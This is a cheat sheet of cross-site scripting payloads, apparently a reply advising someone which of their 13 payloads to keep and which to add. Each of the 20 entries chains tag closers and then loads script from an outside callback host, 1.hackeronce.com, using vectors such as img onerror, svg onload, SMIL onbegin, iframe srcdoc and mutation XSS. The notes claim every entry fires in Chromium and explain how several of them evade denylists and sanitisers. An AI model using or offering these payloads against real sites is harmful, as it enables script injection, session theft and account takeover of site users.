# TESTED PAYLOAD SET - every entry below FIRED in Chromium
# prefix = your closer chain; each payload has its OWN path for attribution

## KEEP from your 13 (4 distinct HTML vectors)
# [A1] script-src -- yours #1-3 - keep ONE, the <x=" tail only matters in an attribute sink
';"><svg></style></noscript></script></title></textarea>"><script src=//1.hackeronce.com/claude/a1></script>

# [A2] img onerror -- yours #5-6 - use src=x not bare src; see note
';"><svg></style></noscript></script></title></textarea>"><img src=x onerror=import('//1.hackeronce.com/claude/a2')>

# [A3] svg script href -- yours #7 - keep
';"><svg></style></noscript></script></title></textarea>"><svg><script href=//1.hackeronce.com/claude/a3 />

# [A4] svg onload -- yours #8 - keep
';"><svg></style></noscript></script></title></textarea>"><svg/onload=import('//1.hackeronce.com/claude/a4')>

## ADD - vectors your 13 do not cover (all verified firing)
# [B1] iframe srcdoc (entity-encoded) -- srcdoc is entity-decoded AFTER sanitising - beats decode-order bugs
';"><svg></style></noscript></script></title></textarea>"><iframe srcdoc="&#60;&#115;&#99;&#114;&#105;&#112;&#116;&#32;&#115;&#114;&#99;&#61;&#47;&#47;&#49;&#46;&#104;&#97;&#99;&#107;&#101;&#114;&#111;&#110;&#99;&#101;&#46;&#99;&#111;&#109;&#47;&#108;&#97;&#98;&#115;&#47;&#98;&#49;&#62;&#60;&#47;&#115;&#99;&#114;&#105;&#112;&#116;&#62;">

# [B2] svg animate onbegin -- SMIL event - almost no denylist covers onbegin
';"><svg></style></noscript></script></title></textarea>"><svg><animate attributeName=x from=0 to=1 dur=0.1s onbegin=import('//1.hackeronce.com/claude/b2')/></svg>

# [B3] svg set onbegin -- same class as B2
';"><svg></style></noscript></script></title></textarea>"><svg><set attributeName=x to=1 onbegin=import('//1.hackeronce.com/claude/b3')/></svg>

# [B4] video source onerror -- source element, missed by img/svg-only filters
';"><svg></style></noscript></script></title></textarea>"><video><source src=x onerror=import('//1.hackeronce.com/claude/b4')></video>

# [B5] audio onerror -- as B4
';"><svg></style></noscript></script></title></textarea>"><audio src=x onerror=import('//1.hackeronce.com/claude/b5')></audio>

# [B6] details ontoggle -- fires on render, no interaction
';"><svg></style></noscript></script></title></textarea>"><details open ontoggle=import('//1.hackeronce.com/claude/b6')><summary>s</summary>x</details>

# [B7] input autofocus onfocus -- fires on render; only ONE autofocus per document
';"><svg></style></noscript></script></title></textarea>"><input autofocus onfocus=import('//1.hackeronce.com/claude/b7')>

# [B8] object data -- no event handler at all - beats on*= stripping
';"><svg></style></noscript></script></title></textarea>"><object data=//1.hackeronce.com/claude/b8></object>

# [B9] link onerror -- link element rarely in allowlists
';"><svg></style></noscript></script></title></textarea>"><link rel=stylesheet href=x onerror=import('//1.hackeronce.com/claude/b9')>

# [B10] iframe javascript: string -- string result replaces the document; needs quotes intact
';"><svg></style></noscript></script></title></textarea>"><iframe src="javascript:'<script src=//1.hackeronce.com/claude/b10><\/script>'"></iframe>

# [B11] popover onbeforetoggle -- newest sink - stale denylists have never heard of it
';"><svg></style></noscript></script></title></textarea>"><div popover id=p onbeforetoggle=import('//1.hackeronce.com/claude/b11')></div><button popovertarget=p autofocus>x</button>

# [B12] svg foreignObject -- HTML smuggled inside SVG - different parser path
';"><svg></style></noscript></script></title></textarea>"><svg><foreignObject width=1 height=1><body xmlns="http://www.w3.org/1999/xhtml"><img src=x onerror=import('//1.hackeronce.com/claude/b12')></body></foreignObject></svg>

# [B13] style @import -- CSS fetch, no script and no handler
';"><svg></style></noscript></script></title></textarea>"><style>@import "//1.hackeronce.com/claude/b13.css";</style>

# [B14] svg image onerror -- SVG image element
';"><svg></style></noscript></script></title></textarea>"><svg><image href=x onerror=import('//1.hackeronce.com/claude/b14')/></svg>

# [B15] mXSS noscript+title -- markup appears only after re-serialisation - beats sanitisers
';"><svg></style></noscript></script></title></textarea>"><noscript><p title="</noscript><img src=x onerror=import('//1.hackeronce.com/claude/b15')>">

# [B16] img srcset onerror -- srcset instead of src
';"><svg></style></noscript></script></title></textarea>"><img srcset=x onerror=import('//1.hackeronce.com/claude/b16')>

## CONTEXT-ONLY - your #4/#9/#10/#11/#12/#13; they produced NO callback in an
## HTML sink, which is correct behaviour, not breakage. Silence from these
## tells you nothing about the sink - send them only to their matching context.
# [C1] $.getScript (yours #4) -- needs a JS context AND jQuery present
# [C2] javascript: (yours #9,#12) -- needs an href/src attribute sink
# [C3] {{...}} (yours #10,#11) -- needs AngularJS/Vue template rendering
# [C4] bare appendChild (yours #13) -- needs a JS context

## DID NOT FIRE in Chromium - drop these if you see them elsewhere
#   <marquee onstart=...>          marquee events removed
#   <table background=javascript:> javascript: blocked in that attribute
#   <form onformdata=...>          needs real FormData construction
#   <isindex type=image ...>       element removed from Chrome